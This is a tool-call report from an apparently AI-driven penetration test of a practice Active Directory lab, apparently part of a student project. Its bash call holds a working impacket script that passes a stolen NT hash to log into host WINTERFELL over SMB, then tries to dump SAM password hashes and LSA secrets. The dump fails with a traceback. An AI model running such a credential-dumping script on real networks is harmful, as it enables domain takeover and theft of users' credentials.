# Tool Call Report: bash

## Basic Info

- **Tool**: bash
- **Call ID**: 3N8F9UpbtiN36J7NwwKRCy2fbki
- **Identifier**: dc11_registry_secrets

## Parameters

### Parsed Parameters (YAML)

``````````yaml
accepted-exit-codes: 0,1
accepted_exit_codes: ""
command: |-
    cd /tmp && timeout 240 python3 - <<'PY'
    import traceback
    from binascii import unhexlify
    from impacket.smbconnection import SMBConnection
    from impacket.examples.secretsdump import RemoteOperations, SAMHashes, LSASecrets
    IP="192.168.56.11"; NT="831486ac7f26860c9e2f51ac91e1a07a"
    s=SMBConnection(IP,IP,sess_port=445,timeout=20); s.login("robb.stark","","NORTH","",unhexlify(NT))
    print("[+] admin smb session on WINTERFELL", flush=True)
    ro=RemoteOperations(s, False, IP)
    try:
        bootKey=ro.getBootKey()
        print("[+] bootKey=", bootKey.hex(), flush=True)
        sam=ro.saveSAM(); sec=ro.saveSECURITY()
        print("[+] SAM/SECURITY hive downloaded", flush=True)
        def cb(hiveType, secret):
            print(hiveType, secret, flush=True)
        SAMHashes(sam, bootKey, perSecretCallback=cb).dump()
        print("--- LSA secrets ---", flush=True)
        LSASecrets(sec, bootKey, perSecretCallback=cb, remoteOps=ro, isRemote=True).dump()
    except Exception:
        traceback.print_exc()
    finally:
        try: ro.finish()
        except Exception: pass
    PY
runtime_id: abeb31d6-5cda-4f61-a413-41e05068056a
shell: ""
timeout: 300
``````````

## Execution Result Preview

``````````
RESULT:
{
  "accepted_exit_codes": [
    0,
    1
  ],
  "duration_ms": 520,
  "exit_code": 0,
  "exit_code_accepted": true,
  "exit_code_available": true,
  "process_completed": true,
  "process_started": true,
  "shell": "bash",
  "termination_reason": "exit",
  "timed_out": false
}

OBSERVATIONS:
[info] Auto-detected linux, using bash shell
[info] Executing bash login shell with 300 seconds timeout
[info] Stdout(stream):
[+] admin smb session on WINTERFELL

[info] Stderr(stream):
/home/djx/.local/lib/python3.8/site-packages/OpenSSL/SSL.py:16: CryptographyDeprecationWarning: Python 3.8 is no longer supported by the Python core team and support for it is deprecated in cryptography. The next release of cryptography will remove support for Python 3.8.
  from cryptography import x509
Traceback (most recent call last):
  File "<stdin>", line 10, in <module>
  File "/home/djx/.local/lib/python3.8/site-packages/impacket/examples/secretsdump.py", line 931, in getBootKey
    ans = rrp.hOpenLocalMachine(self.__rrp)
  File "/home/djx/.local/lib/python3.8/site-packages/impacket/dcerpc/v5/rrp.py", line 766, in hOpenLocalMachine
    return dce.request(request)
AttributeError: 'NoneType' object has no attribute 'request'

[info] Process observation complete in 520ms: exit_code=0, exit_code_available=true, accepted=true, timed_out=false


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/18_bash_dc11_registry_secrets/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/18_bash_dc11_registry_secrets/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/18_bash_dc11_registry_secrets/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/18_bash_dc11_registry_secrets/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/18_bash_dc11_registry_secrets/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/18_bash_dc11_registry_secrets/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261207-130148-pid1538164/aispace/1_session_20261207_4253b/task_plan-taskd03f0070-2045-4687-87aa-c2bd8548a35f_域内枚举横向移动与权限提升/tool_calls/18_bash_dc11_registry_secrets/manifest.json)
